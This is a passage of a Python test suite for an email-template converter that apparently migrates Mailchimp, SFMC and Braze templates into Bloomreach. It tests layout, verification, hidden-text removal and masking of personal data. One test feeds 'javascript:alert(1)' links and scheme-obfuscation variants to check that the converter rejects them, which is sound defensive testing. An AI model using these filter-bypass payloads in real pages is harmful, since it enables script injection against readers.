            "<tr><td align=\"center\" style=\"padding:16px 32px 32px\">", "%%[ IF @tier == \"Gold\" THEN ]%%<tr><td align=\"center\" style=\"padding:16px 32px 32px\">", 1)
        report = self.analyze(self.fixture("sfmc-span.html", src))
        self.assertTrue(report["tokens_lost_in_layout"] or report["control_flow_split_across_blocks"], report)

    def test_missing_unsubscribe_blocks_the_build(self):
        _, result, _, _, _, _ = self.convert(FX / "plain.html")
        self.assertFalse(result["ok"])
        self.assertTrue(any("unsubscribe" in e.lower() for e in result["errors"]))
        self.assertTrue(any("empty" in w for w in result["warnings"]))

    def test_missing_company_address_blocks_the_build(self):
        mapping = self.mapping()
        mapping["organization"].pop("full_address")
        _, result, _, _, _, _ = self.convert(FX / "mailchimp.html", mapping=mapping)
        self.assertFalse(result["ok"])
        self.assertTrue(any("full address" in e for e in result["errors"]), result["errors"])

    def test_condition_split_across_blocks_is_an_error(self):
        mapping = self.mapping("sfmc.mapping.json")
        mapping["tokens"]["%%[ ELSE ]%%"] = "{% endif %}{% endif %}"   # unbalanced on purpose
        _, result, _, _, _, _ = self.convert(FX / "sfmc.html", mapping=mapping)
        self.assertFalse(result["ok"])
        self.assertTrue(any("Jinja syntax error" in e for e in result["errors"]), result["errors"])

    def test_event_data_with_now_trigger_is_an_error(self):
        _, result, _, _, _, _ = self.convert(FX / "mailchimp.html", mapping=self.mapping(tokens={"*|TIER|*": "{{ event.tier }}"}))
        self.assertTrue(any("trigger-event data" in e for e in result["errors"]), result["errors"])

    def test_mapping_token_wins_over_built_in_rule(self):
        mapping = self.mapping(tokens={"*|FNAME|*": "{{ customer.nickname | default('pal', true) }}"})
        _, result, html, _, _, _ = self.convert(FX / "mailchimp.html", mapping=mapping)
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("customer.nickname", html)

    def test_jinja_inside_text_survives_html_parsing(self):
        mapping = self.mapping("sfmc.mapping.json")
        mapping["tokens"]['%%[ IF @tier == "Gold" THEN ]%%'] = "{% if customer.orders > 1 and customer.loyalty_tier %}"
        _, result, html, _, _, _ = self.convert(FX / "sfmc.html", mapping=mapping)
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("{% if customer.orders > 1 and customer.loyalty_tier %}", html)

    # ---- layout, payload, plan, verify ------------------------------------------------------
    def test_layout_and_payload(self):
        report, result, html, payload, _, _ = self.convert(FX / "mailchimp.html")
        self.assertEqual(report["block_types"].get("button"), 1)
        self.assertEqual(report["block_types"].get("social"), 1)
        email = payload["nodes"][-1]
        bee = json.loads(email["design"]["data"]["beefree_template"])
        self.assertIn("two-columns-6-6-empty", [row["type"] for row in bee["page"]["rows"]])
        self.assertEqual(email["design"]["type"], "beefree")
        self.assertNotIn("frequency_policy", email)          # the project's default applies
        self.assertNotIn("tracking_consent_categories", email)
        self.assertEqual((email["transfer_identity"], email["transfer_user_identity"]), (True, "first_click"))
        self.assertEqual([n["type"] for n in payload["nodes"]], ["now-trigger", "condition", "send-email-action"])
        cond = payload["nodes"][1]["customer_filter"]["filters"][0]
        self.assertEqual(cond["attribute"], {"type": "segmentation", "id": "0123456789abcdef01234567"})
        self.assertIn({"source": {"node_id": 1, "connector_index": 1}, "destination": {"node_id": 2, "connector_index": 0}},
                      payload["connections"])
        self.assertIn("https://cdn.example.com/media/logo.png", html)
        self.assertTrue(any("old ESP" in w for w in result["warnings"]))
        self.assertNotIn("open.php", html)

    def test_plan_shape(self):
        _, _, _, _, plan, _ = self.convert(FX / "mailchimp.html")
        self.assertEqual((plan["project_id"], plan["project_name"]), ("p-example", "Example sandbox"))
        tools = [c["tool"] for c in plan["changes"]]
        self.assertEqual(tools[-1], "create_scenario")
        self.assertTrue(all(t == "import_media_file" for t in tools[:-1]) and len(tools) > 1)
        self.assertEqual(plan["changes"][-1]["after"]["transfer_user_identity"], "first_click")
        for c in plan["changes"]:
            self.assertEqual((c["kind"], c["live_impact"], c["undo"]), ("create", "none", []))
            self.assertTrue(c["undo_note"])
            self.assertIn(c["status"], ("ready", "blocked"))
        self.assertEqual(plan["batches"], [[c["n"] for c in plan["changes"][:-1]], [plan["changes"][-1]["n"]]])
        self.assertNotIn("mcusercontent.com/abc123/images/logo.png",           # already rehosted in image_map
                         json.dumps([c["payload"] for c in plan["changes"][:-1]]))

    def test_now_trigger_without_audience_is_blocked(self):
        meta = self.meta()
        del meta["audience"]
        _, result, _, payload, plan, _ = self.convert(FX / "mailchimp.html", meta=meta)
        self.assertTrue(result["ok"])
        self.assertEqual(plan["changes"][-1]["status"], "blocked")
        self.assertIn("everyone with consent", " ".join(plan["changes"][-1]["problems"]))
        self.assertEqual([n["type"] for n in payload["nodes"]], ["now-trigger", "send-email-action"])
        _, _, _, _, plan, _ = self.convert(FX / "mailchimp.html", meta=self.meta(audience="all"))
        self.assertEqual(plan["changes"][-1]["status"], "ready")

    def test_verify(self):
        _, _, _, payload, plan, _ = self.convert(FX / "mailchimp.html")
        last = plan["changes"][-1]["n"]
        rec = {"_id": "s1", "name": payload["name"], "status": "inactive", "nodes": payload["nodes"]}
        rec["nodes"][-1] = {**rec["nodes"][-1], "frequency_policy": "Default"}
        rec["nodes"][1] = {**rec["nodes"][1], "evaluate_jinja": False}  # Bloomreach adds this on save
        rb = self.json_file("rb.json", {"success": True, "data": rec})
        img = self.json_file("img.json", {"success": True, "data": {"variants": {"original": {"url": "https://cdn.example/x.png"}}}})
        r = self.script("verify", "--plan", self.dir / "out/plan.json", "--readback", f"{last}=" + str(rb), "--readback", "1=" + str(img))
        out = json.loads(r.stdout)
        states = {x["n"]: x["state"] for x in out["results"]}
        self.assertEqual(states, {1: "in_place", last: "in_place"}, out)
        self.assertEqual(out["results"][0]["saved_settings"]["frequency_policy"], "Default")
        # third review: a trailing newline or CRLF line endings in the read-back still match
        html0 = rec["nodes"][-1]["design"]["data"]["jinja_html"]
        for variant in (html0 + "\n", html0.replace("\n", "\r\n") + "\r\n"):
            rec2 = json.loads(json.dumps(rec))
            rec2["nodes"][-1]["design"]["data"]["jinja_html"] = variant
            rb3 = self.json_file("rb3.json", {"success": True, "data": rec2})
            out = json.loads(self.script("verify", "--plan", self.dir / "out/plan.json", "--readback", f"{last}=" + str(rb3)).stdout)
            self.assertEqual(out["results"][0]["state"], "in_place", out)
        # a different audience or identity transfer in the saved scenario is reported
        rec["nodes"][1] = {**rec["nodes"][1], "customer_filter": {"filters": [], "formula": ""}}
        rec["nodes"][-1] = {**rec["nodes"][-1], "transfer_user_identity": "disabled"}
        rb = self.json_file("rb2.json", {"success": True, "data": rec})
        out = json.loads(self.script("verify", "--plan", self.dir / "out/plan.json", "--readback", f"{last}=" + str(rb)).stdout)
        self.assertEqual({m["field"] for m in out["results"][0]["mismatches"]}, {"audience condition", "transfer_user_identity"})
        rec["status"] = "active"
        rb = self.json_file("rb.json", {"success": True, "data": rec})
        out = json.loads(self.script("verify", "--plan", self.dir / "out/plan.json", "--readback", f"{last}=" + str(rb)).stdout)
        self.assertIn("alert", out["results"][0])
        err = self.json_file("err.json", {"success": False, "error": "403 forbidden for project"})
        r = self.script("verify", "--plan", self.dir / "out/plan.json", "--readback", f"{last}=" + str(err))
        self.assertEqual(r.returncode, 1)

    def test_inline_block_columns(self):
        self.analyze(FX / "hubspot.html")
        model = json.loads((self.dir / "out/model.json").read_text(encoding="utf-8"))
        self.assertTrue(any(len(r["columns"]) == 2 for r in model["rows"]))

    def test_tracking_hosts_match_hostnames_only(self):
        src = ('<html><body><table width="600"><tr><td><p><a href="https://click.example.com/abc">Shop</a> '
               '<a href="https://www.example.com/blog/mailchimp.com-vs-us">Read</a> '
               '<a href="{{ consent.page }}">Unsubscribe</a> Example Co</p></td></tr></table></body></html>')
        report, result, _, _, _, _ = self.convert(self.fixture("track.html", src))
        self.assertEqual(report["click_tracking_hosts"], ["click.example.com"])
        self.assertFalse(any("old ESP" in w for w in result["warnings"]))
        self.assertTrue(any("click-tracking" in w for w in result["warnings"]))

    # ---- layout corrections from a reviewed live migration ------------------------------------
    BAND = ('<html><body><table width="600" align="center">'
            '<tr><td><p style="font-size:16px;line-height:30px;margin:0">Body copy with <span style="line-height:30px">'
            'loose</span> spacing.</p></td></tr>'
            '<tr><td><p style="font-size:40px;line-height:42px;margin:0">Big heading</p></td></tr>'
            '<tr><td><table width="100%"><tr><td width="33%"><img src="https://cdn.example.com/a.jpg" width="175"></td>'
            '<td width="33%"><img src="https://cdn.example.com/b.jpg" width="175"></td>'
            '<td width="33%"><img src="https://cdn.example.com/c.jpg" width="175"></td></tr></table></td></tr>'
            '<tr><td style="background-color:#222222" align="left"><img src="https://cdn.example.com/tree.png" width="23"></td></tr>'
            '<tr><td style="height:10px;line-height:10px;font-size:1px">&nbsp;</td></tr>'
            '<tr><td style="background-color:#222222"><p style="color:#ffffff;font-size:14px;line-height:16px;margin:0">Thanks</p></td></tr>'
            '<tr><td style="height:10px;line-height:10px;font-size:1px">&nbsp;</td></tr>'
            '<tr><td style="height:10px;line-height:10px;font-size:1px">&nbsp;</td></tr>'
            '<tr><td style="background-color:#222222"><p style="color:#ffffff;font-size:10px;margin:0">Example Co, 1 Main St '
            '<a href="{{ consent.page }}">Unsubscribe</a></p></td></tr>'
            '</table></body></html>')

    def band_bee(self):
        _, result, html, payload, _, _ = self.convert(self.fixture("band.html", self.BAND))
        self.assertTrue(result["ok"], result)
        return result, html, json.loads(payload["nodes"][-1]["design"]["data"]["beefree_template"])

    @staticmethod
    def modules(bee, kind):
        return [m for r in bee["page"]["rows"] for c in r["columns"] for m in c["modules"] if m["type"].endswith(kind)]

    def test_same_background_rows_merge_into_one(self):
        result, _, bee = self.band_bee()
        dark = [r for r in bee["page"]["rows"] if r["content"]["style"]["background-color"] == "#222222"]
        self.assertEqual(len(dark), 1)
        mods = dark[0]["columns"][0]["modules"]
        self.assertEqual([m["type"].split("-")[-1] for m in mods], ["image", "spacer", "text", "spacer", "text"])
        self.assertEqual(mods[3]["descriptor"]["spacer"]["style"]["height"], "20px")  # adjacent spacers joined
        self.assertTrue(any("merged into one row" in k for k in result["changes"]))

    def test_each_source_section_is_its_own_row(self):
        """sections.html: a white 600px container on a grey page, one section per <tr>, a dark footer built from two
        bands with a gap. Each section is a row with a name that says what it is; the dark band is one row."""
        _, result, html, payload, _, _ = self.convert(FX / "sections.html")
        self.assertTrue(result["ok"], result["errors"])
        rows = json.loads(payload["nodes"][-1]["design"]["data"]["beefree_template"])["page"]["rows"]
        names = [r["metadata"]["name"].split(" - ")[0] for r in rows]
        self.assertEqual(names, ["Logo", "Text", "Hero image", "Text and button", "Text", "Product grid", "Text", "Footer"])
        self.assertEqual([r["type"] for r in rows].count("three-columns-empty"), 1)
        footer = rows[-1]
        self.assertEqual(footer["content"]["style"]["background-color"], "#222222")
        self.assertEqual([m["type"].split("-")[-1] for m in footer["columns"][0]["modules"]], ["image", "image", "spacer", "text"])
        # the gap after the call to action joined its section instead of becoming a row
        self.assertEqual(rows[3]["columns"][0]["modules"][-1]["type"].split("-")[-1], "spacer")
        self.assertEqual(html.count('<tr><td style="background:'), len(rows))  # jinja_html has the same rows

    def test_body_text_gets_one_relative_line_height(self):
        _, html, bee = self.band_bee()
        texts = {m["descriptor"]["text"]["html"]: m for m in self.modules(bee, "text")}
        body = next(m for k, m in texts.items() if "Body copy" in k)
        self.assertEqual(body["descriptor"]["text"]["style"]["line-height"], "150%")
        inner = body["descriptor"]["text"]["html"]
        self.assertNotIn("30px", inner)
        self.assertIn("line-height:150%", inner)
        heading = next(m for k, m in texts.items() if "Big heading" in k)
        self.assertIn("line-height:42px", heading["descriptor"]["text"]["html"])  # headings keep the source's
        self.assertNotIn("line-height:30px", html)  # jinja_html matches the Visual Builder

    def test_image_width_follows_percent_and_alignment(self):
        _, _, bee = self.band_bee()
        imgs = self.modules(bee, "image")
        grid = [m for m in imgs if m["descriptor"]["image"]["percWidth"] == 88]
        self.assertEqual(len(grid), 3)
        self.assertEqual({m["descriptor"]["computedStyle"]["width"] for m in grid}, {"176px"})
        tree = next(m for m in imgs if m["descriptor"]["image"]["percWidth"] == 4)
        self.assertEqual(tree["descriptor"]["computedStyle"]["width"], "24px")
        self.assertEqual(tree["descriptor"]["computedStyle"]["class"], "left fixedwidth")


    def test_white_footer_link_is_not_the_page_link_colour(self):
        _, _, bee = self.band_bee()
        self.assertNotEqual(bee["page"]["body"]["content"]["computedStyle"]["linkColor"].lower(), "#ffffff")

    def long_email(self):
        rows = "".join(f'<tr><td><p style="font-size:16px;margin:0">Paragraph {i} '
                       + "with enough copy to make the email long. " * 12 + "</p></td></tr>" for i in range(70))
        return ('<html><body><table width="600" align="center">' + rows +
                '<tr><td><p style="font-size:10px">Example Co, 1 Main St <a href="{{ consent.page }}">Unsubscribe</a></p></td></tr>'
                '</table></body></html>')

    def test_large_email_is_blocked_not_pasted(self):
        _, result, _, _, plan, _ = self.convert(self.fixture("long.html", self.long_email()))
        self.assertTrue(result["ok"], result)          # the email built; only the push is blocked
        self.assertTrue(result["too_large_to_push"])
        last = plan["changes"][-1]
        self.assertEqual((last["tool"], last["status"]), ("create_scenario", "blocked"))
        self.assertTrue(any(p.startswith("too large to push (") for p in last["problems"]), last["problems"])
        self.assertEqual(plan["batches"], [])
        self.assertFalse((self.dir / "out/clipboard.json").exists())
        self.assertTrue((self.dir / "out/email.html").exists() and (self.dir / "out/bee.json").exists())

    # ---- second review ------------------------------------------------------------------------
    def test_audience_must_be_an_id_or_all(self):
        for bad in ("Newsletter subscribers", "ALL", False, [], {"segment": "VIP"},
                    {"segmentation_id": "Newsletter subscribers"}, {"segmentation_id": " "}, {"segmentation_id": 12345},
                    {"segmentation_id": ["0123456789abcdef01234567"]}, {"segmentation_id": "0123456789abcdef01234567", "segment": " "}):
            _, result, _, payload, plan, _ = self.convert(FX / "mailchimp.html", meta=self.meta(audience=bad))
            self.assertFalse(result["ok"], bad)
            self.assertTrue(any("meta.audience must be" in e for e in result["errors"]), (bad, result["errors"]))
            self.assertEqual(plan["changes"][-1]["status"], "blocked")
            self.assertNotIn("condition", [n["type"] for n in payload["nodes"]])
        _, result, _, payload, plan, _ = self.convert(FX / "mailchimp.html", meta=self.meta(audience="all"))
        self.assertTrue(result["ok"], result["errors"])
        self.assertEqual(plan["changes"][-1]["status"], "ready")
        # no segment named: the whole segmentation, and the plan says so
        _, result, _, _, plan, _ = self.convert(FX / "mailchimp.html", meta=self.meta(audience={"segmentation_id": "0123456789abcdef01234567"}))
        self.assertTrue(result["ok"], result["errors"])
        self.assertTrue(any("any segment of segmentation 0123456789abcdef01234567" in w
                            for w in plan["changes"][-1]["warnings"]), plan["changes"][-1]["warnings"])

    def test_tag_split_by_empty_elements_is_an_error(self):
        for split in ("{<span></span>{ customer.email }}", "{<o:p></o:p>{ customer.email }}",
                      "{<script></script>{ customer.email }}", "{<style></style>% if customer.vip %}"):
            src = (f'<html><body><table width="600"><tr><td><p>Hi {split}</p>'
                   '<p><a href="*|UNSUB|*">Unsubscribe</a></p></td></tr></table></body></html>')
            _, result, _, _, _, _ = self.convert(self.fixture("split.html", src), esp="mailchimp")
            self.assertFalse(result["ok"], split)
            self.assertTrue(any("didn't come from a translated token" in e or "split template delimiter" in e
                                for e in result["errors"]), (split, result["errors"]))

    def test_more_hidden_patterns(self):
        hidden = ['<span style="opacity:0%">H1</span>', '<span style="opacity:0.01">H2</span>',
                  '<span style="font-size:0">H3</span>', '<a href="https://x.example/" style="font-size:0px">H4</a>',
                  '<div style="width:0;height:0;overflow:hidden">H5</div>', '<span style="visibility:collapse">H6</span>',
                  '<div style="position:absolute;left:-9999px">H7</div>', '<span style="clip:rect(0 0 0 0);position:absolute">H8</span>',
                  '<span class="hm">H9</span>', '<span class="hn">H10</span>']
        src = ('<html><head><style>@media all { .hm { display:none } } span:not(.keep).hn { display:none }</style></head>'
               '<body><table width="600"><tr><td style="font-size:0;line-height:0"><img src="https://img.example/a.png" width="600"></td></tr>'
               '<tr><td><p>Visible ' + " ".join(hidden) + '</p><p><a href="*|UNSUB|*">Unsubscribe</a></p></td></tr></table></body></html>')
        report, result, html, _, _, _ = self.convert(self.fixture("hidden2.html", src), esp="mailchimp")
        self.assertTrue(result["ok"], result["errors"])
        for n in range(1, 11):
            self.assertNotIn(f"H{n}<", html)
            self.assertNotRegex(html, rf"\bH{n}\b")
        self.assertIn("Visible", html)
        self.assertNotIn("x.example", html)               # the link whose text was hidden is dropped too
        self.assertIn("img.example/a.png", html)           # an image in a font-size:0 cell stays

    def test_hidden_content_review_three_cases(self):
        """Third review: each of these reached the email. Each hidden text is a different word; none may survive."""
        head = ("<style>.a{display:none!important} @media ALL{.b{display:none}} "
                "@media all and (min-width:0){.c{display:none}} @media (min-width:1px){.d{display:none}} "
                "@media screen, print{.e{display:none}} @supports (display:grid){.f{display:none}} "
                "@media (max-width:600px){.mobile{display:none}}</style>")
        inline = ["display:/**/none", "position:absolute;left:-100vw", "position:absolute;left:-60em",
                  "position:absolute;left:calc(-9999px)", "text-indent:-9999px", "margin-left:-9999px",
                  "clip-path:inset(50%)", "transform:scale(0)", "font-size:0.5px",
                  "position:absolute;width:1px;height:1px;overflow:hidden", "overflow:clip;height:0",
                  "opacity:0.06", "color:transparent", "color:rgba(0,0,0,0)"]
        cells = ['<div style="display:none">Preheader text</div><p class="a" style="display:block">HIDA</p>'] + [f'<p class="{c}">HID{c.upper()}</p>' for c in "bcdef"]
        cells += [f'<p style="{st}">HIDDEN{n}X</p>' for n, st in enumerate(inline)]
        src = (f"<html><head>{head}</head><body><table width=\"600\"><tr><td>" + "".join(cells) +
               '<p class="mobile">Desktop copy</p><p>Visible</p><p><a href="*|UNSUB|*">Unsubscribe</a> *|LIST:ADDRESS|*</p>'
               "</td></tr></table></body></html>")
        report = self.analyze(self.fixture("hidden3.html", src), esp="mailchimp")
        model = (self.dir / "out/model.json").read_text(encoding="utf-8")
        for word in ["HIDA", "HIDB", "HIDC", "HIDD", "HIDE", "HIDF"] + [f"HIDDEN{n}X" for n in range(len(inline))]:
            self.assertNotIn(word, model, word)
        self.assertIn("Visible", model)
        self.assertIn("Desktop copy", model)  # hidden only on small screens: kept
        self.assertGreaterEqual(report["hidden_elements_dropped"], 20)

    def test_text_on_a_background_it_cant_read_is_kept(self):
        """Review of the polish PR: white text on a named or hsl() background was judged against the page and removed."""
        cases = ['<td style="background-color:navy"><p style="color:white">KEEP-NAVY</p></td>',
                 '<td style="background-color:red"><p style="color:#ffffff">KEEP-RED</p></td>',
                 '<td style="background-color:hsl(0,0%,0%)"><p style="color:#fff">KEEP-HSL</p></td>',
                 '<td bgcolor="navy"><p style="color:white">KEEP-BGCOLOR</p></td>',
                 '<td style="background:#000"><p style="color:#fff">KEEP-HEX</p></td>',
                 # review: a gradient was judged by its first colour stop
                 '<td style="background:linear-gradient(90deg,#fff,#000)"><p style="color:#fff">KEEP-GRADIENT</p></td>',
                 '<td style="background-image:radial-gradient(circle,#ffffff,#000000)"><p style="color:#fff">KEEP-RADIAL</p></td>',
                 '<td style="background-image:repeating-linear-gradient(45deg,#fff 0,#000 10px)"><p style="color:white">KEEP-REPEATING</p></td>',
                 '<td style="background:none"><p style="color:#fff">DROP-ON-PAGE</p></td>']
        src = ('<html><body style="background:#ffffff"><div style="display:none">Preheader</div><table width="600">'
               + "".join(f"<tr>{c}</tr>" for c in cases) +
               '<tr><td><p><a href="*|UNSUB|*">Unsubscribe</a> *|LIST:ADDRESS|*</p></td></tr></table></body></html>')
        _, result, html, _, _, _ = self.convert(self.fixture("bgs.html", src), esp="mailchimp")
        self.assertTrue(result["ok"], result["errors"])
        for word in ("KEEP-NAVY", "KEEP-RED", "KEEP-HSL", "KEEP-BGCOLOR", "KEEP-HEX", "KEEP-GRADIENT", "KEEP-RADIAL",
                     "KEEP-REPEATING"):
            self.assertIn(word, html, word)
        self.assertNotIn("DROP-ON-PAGE", html)
        # what the colour rule removed is listed for the user
        self.assertTrue(any("same colour as their background" in w and "DROP-ON-PAGE" in w for w in result["warnings"]),
                        result["warnings"])

    def test_translated_off_screen_and_background_coloured_text_are_dropped(self):
        """Review of #44: transform:translateX(-9999px), and white text on a white background, got through."""
        src = ('<html><body style="background:#ffffff"><div style="display:none">Preheader</div><table width="600"><tr><td>'
               '<p style="transform:translateX(-9999px)">HIDDEN-SHIFT</p><p style="transform:translate(-100vw, 0)">HIDDEN-VW</p>'
               '<p style="color:#fff">HIDDEN-WHITE</p><p style="color:rgb(255, 255, 255)">HIDDEN-RGB</p>'
               '<div style="background:#123456"><p style="color:#123456">HIDDEN-ONBLUE</p><p style="color:#fff">On blue</p></div>'
               '<div style="background:url(https://img.example.com/hero.jpg)"><p style="color:#fff">Over the photo</p></div>'
               '<table background="https://img.example.com/b.jpg"><tr><td><p style="color:#ffffff">Over the table photo</p></td></tr></table>'
               '<p style="transform:translateX(10px)">Nudged</p><p>Visible</p>'
               '<p><a href="*|UNSUB|*">Unsubscribe</a> *|LIST:ADDRESS|*</p></td></tr></table></body></html>')
        self.analyze(self.fixture("shift.html", src), esp="mailchimp")
        model = json.dumps(json.loads((self.dir / "out/model.json").read_text(encoding="utf-8"))["rows"])  # the email, not the report
        for word in ("HIDDEN-SHIFT", "HIDDEN-VW", "HIDDEN-WHITE", "HIDDEN-RGB", "HIDDEN-ONBLUE"):
            self.assertNotIn(word, model, word)
        for word in ("On blue", "Over the photo", "Over the table photo", "Nudged", "Visible"):
            self.assertIn(word, model, word)

    def test_row_name_keeps_a_space_between_heading_and_text(self):
        src = ('<html><body><table width="600"><tr><td><h1>Voucher check</h1><p>Your code is below</p></td></tr>'
               '<tr><td><p><a href="*|UNSUB|*">Unsubscribe</a> *|LIST:ADDRESS|*</p></td></tr></table></body></html>')
        _, result, _, payload, _, _ = self.convert(self.fixture("names.html", src), esp="mailchimp")
        names = [r["metadata"]["name"] for r in json.loads(payload["nodes"][-1]["design"]["data"]["beefree_template"])["page"]["rows"]]
        self.assertTrue(any("Voucher check Your code" in n for n in names), names)

    def test_sent_copy_detection_variants(self):
        src = ('<html><body><table width="600"><tr><td><p>'
               '<a href="https://shop.example/?ref=jane.doe%40example.com">a</a> '
               '<a href="https://shop.example/?subscriberKey=0035f00000ABCdef">b</a> '
               '<a href="https://shop.example/?contact-id=88213">c</a> '
               '<a href="https://shop.example/p?id=1234">product</a> '
               '<a href="https://shop.example/?mkt_tok=MDc4LVhSVC0zNzIAAAGRx">d</a></p>'
               '<p><a href="*|UNSUB|*">Unsubscribe</a></p></td></tr></table></body></html>')
        report = self.analyze(self.fixture("sent2.html", src), esp="mailchimp")
        found = json.dumps(report["personal_data_from_sent_copy"])
        for k in ("email address", "subscriberKey=", "contact-id=", "mkt_tok="):
            self.assertIn(k, found)
        self.assertNotIn("'id='", found)                 # a short product ID isn't a recipient ID
        self.assertNotIn("jane.doe", found)

    def test_recipient_id_params_by_shape(self):
        """Third review: id=/cid= are judged by the shape of the value, not its length; qs= and _ri_ are IDs."""
        ok_links = ["?cid=email_20261201_newsletter", "?cid=EM-2026-AUTUMN-LAUNCH",
                    "?id=1a2B3cD4eF5gH6iJ7kL8mN9oP0qR1sT2u", "?id=womens-boots-12345", "?id=1234"]
        bad_links = ["?id=6543210987654", "?cid=48213377102", "?id=9f86d081884c7d65",
                     "?id=123e4567-e89b-12d3-a456-426614174000", "?qs=3a1b9c", "?_ri_=X0Gzc2X%3DYQpglLjHJlTQ"]
        links = "".join(f'<a href="https://shop.example/{q}">l{n}</a> ' for n, q in enumerate(ok_links + bad_links))
        src = ('<html><body><table width="600"><tr><td><p>' + links + '</p>'
               '<p><a href="*|UNSUB|*">Unsubscribe</a> *|LIST:ADDRESS|*</p></td></tr></table></body></html>')
        report = self.analyze(self.fixture("ids.html", src), esp="mailchimp")
        found = [f["kind"] for f in report["personal_data_from_sent_copy"]]
        self.assertEqual(sorted(found), sorted(["recipient ID parameter 'id='"] * 3 + ["recipient ID parameter 'cid='",
                                                "recipient ID parameter 'qs='", "recipient ID parameter '_ri_='"]))
        # a parameter the user confirmed is the same for everyone passes the build; the rest still block it
        _, result, _, _, _, _ = self.convert(self.dir / "ids.html", mapping=self.mapping(allowed_url_params=["cid"]))
        errs = " ".join(result["errors"])
        self.assertNotIn("'cid='", errs)
        self.assertIn("'id='", errs)
        self.assertIn('add "id" to mapping.allowed_url_params', errs)

    def test_render_preview_masks_filtered_and_nested_values(self):
        html = self.dir / "e.html"
        html.write_text("<p>Hi {{ customer.first_name | upper }} {{ customer.last_name }} / {{ customer.address.city }} / "
                        "{{ customer.tags | join(',') }}</p>", encoding="utf-8")
        ctx = self.json_file("ctx.json", {"customer": {"first_name": "Jane", "last_name": "Doe",
                                                       "address": {"city": "Springfield"}, "tags": ["vip-jane", "gold"]}})
        out = json.loads(self.script("render-check", "--html", html, "--context", ctx).stdout)
        prev = out["visible_text_preview"]
        for v in ("JANE", "Jane", "Doe", "Springfield", "vip-jane", "gold"):
            self.assertNotIn(v, prev)

    def test_render_preview_masks_transformed_values(self):
        """Review of #44: arithmetic, a slice, reverse and list|join printed values the masking didn't know."""
        html = self.dir / "e3.html"
        html.write_text("<p>Total {{ event.total * 2 }} / {{ aggregates.orders + 1 }} / ends {{ customer.phone[-4:] }} / "
                        "{{ customer.first_name | reverse }} / {{ customer.last_name | list | join('.') }} / "
                        "{% if customer.tier == 'Gold' %}Gold perks inside{% else %}Standard copy{% endif %}</p>", encoding="utf-8")
        ctx = self.json_file("ctx3.json", {"customer": {"phone": "+1 555 867 5309", "first_name": "Jane", "last_name": "Doe",
                                                        "tier": "Gold"},
                                           "event": {"total": 61.5}, "aggregates": {"orders": 17}})
        prev = json.loads(self.script("render-check", "--html", html, "--context", ctx).stdout)["visible_text_preview"]
        for v in ("123.0", "18", "5309", "enaJ", "D.o.e"):
            self.assertNotIn(v, prev)
        self.assertIn("Total", prev)
        self.assertIn("perks inside", prev)  # copy written in the template stays readable

    def test_render_preview_masks_address_parts_and_numbers(self):
        """Third review: the local part of an address, and event and aggregate numbers, were shown unmasked."""
        html = self.dir / "e2.html"
        html.write_text("<p>{{ customer.email.split('@')[0] }} / {{ event.total }} / {{ aggregates.orders }}</p>", encoding="utf-8")
        ctx = self.json_file("ctx2.json", {"customer": {"email": "jane.doe@example.com"}, "event": {"total": 1234.5},
                                           "aggregates": {"orders": 17}})
        prev = json.loads(self.script("render-check", "--html", html, "--context", ctx).stdout)["visible_text_preview"]
        for v in ("jane", "doe", "1234.5", "17"):
            self.assertNotIn(v, prev)

    def test_liquid_and_or_mix_and_contains(self):
        result, _ = self.tokens_out("braze", ["{% if ${a} == 'x' and ${b} == 'y' or ${c} == 'z' %}t{% endif %}"])
        self.assertTrue(any("No translation" in e for e in result["errors"]), result["errors"])
        result, html = self.tokens_out("braze", ["{% if ${tags} contains 'vip' %}t{% endif %}"])
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("{% if 'vip' in customer.tags %}", html)

    def test_braze_event_property_with_a_space(self):
        result, html = self.tokens_out("braze", ["{{event_properties.${item name}}}"],
                                       meta=self.meta(trigger={"type": "event", "event": "purchase"}))
        self.assertIn("{{ event['item name'] }}", html)
        self.assertNotIn("customer['item name']", html)

    def test_jinja_condition_in_subject(self):
        _, result, html, _, _, _ = self.convert(FX / "mailchimp.html",
                                                meta=self.meta(subject="{% if customer.first_name %}{{ customer.first_name }}, {% endif %}new in"))
        self.assertTrue(result["ok"], result["errors"])

    def test_utf16_export(self):
        p = self.dir / "u16.html"
        p.write_bytes(("<html><body><table width='600'><tr><td><p>Café £10</p><p><a href='*|UNSUB|*'>Unsubscribe</a></p>"
                       "</td></tr></table></body></html>").encode("utf-16"))
        _, result, html, _, _, _ = self.convert(p, esp="mailchimp")
        self.assertIn("Café £10", html)

    def test_rgb_white_link_and_javascript_href(self):
        src = ('<html><body style="background-color:rgb(255,255,255)"><table width="600"><tr><td><p>'
               '<a href="https://shop.example/" style="color:rgb(255, 255, 255)">a</a> '
               '<a href="javascript:alert(1)">b</a></p><p><a href="*|UNSUB|*">Unsubscribe</a></p></td></tr></table></body></html>')
        _, result, _, payload, _, _ = self.convert(self.fixture("js.html", src), esp="mailchimp")
        self.assertTrue(any("javascript:" in e for e in result["errors"]), result["errors"])
        # third review: a tab or line break inside the scheme (browsers ignore them)
        for scheme in ("java&#9;script:alert(1)", "java&#x0A;script:alert(1)", "java\tscript:alert(1)", "java&Tab;script:alert(1)"):
            _, result, _, _, _, _ = self.convert(self.fixture("js2.html", src.replace("javascript:alert(1)", scheme)), esp="mailchimp")
            self.assertTrue(any("javascript:" in e for e in result["errors"]), (scheme, result["errors"]))
        bee = json.loads(payload["nodes"][-1]["design"]["data"]["beefree_template"])
        self.assertNotEqual(bee["page"]["body"]["content"]["computedStyle"]["linkColor"].lower(), "#ffffff")

    def test_verify_catches_a_different_email(self):
        _, _, _, payload, plan, _ = self.convert(FX / "mailchimp.html")
        last = plan["changes"][-1]["n"]
        rec = {"_id": "s1", "name": payload["name"], "status": "draft", "nodes": payload["nodes"]}
        rec["nodes"][-1]["design"]["data"]["jinja_html"] = "<p>Some other email</p>"
        rb = self.json_file("rb.json", {"success": True, "data": rec})
        out = json.loads(self.script("verify", "--plan", self.dir / "out/plan.json", "--readback", f"{last}=" + str(rb)).stdout)
        self.assertEqual(out["results"][0]["state"], "not_in_place")
        self.assertIn("jinja_html", {m["field"] for m in out["results"][0]["mismatches"]})

    def test_identity_transfer_is_in_the_plan_text(self):
        _, _, _, _, plan, _ = self.convert(FX / "mailchimp.html")
        self.assertTrue(any("Identity transfer is set to first_click" in w for w in plan["changes"][-1]["warnings"]))

    def test_design_keeps_template_tags_in_links(self):
        """Saving in the Visual Builder rebuilds the HTML from the design (sandbox, 2026-12-07): links and alt text
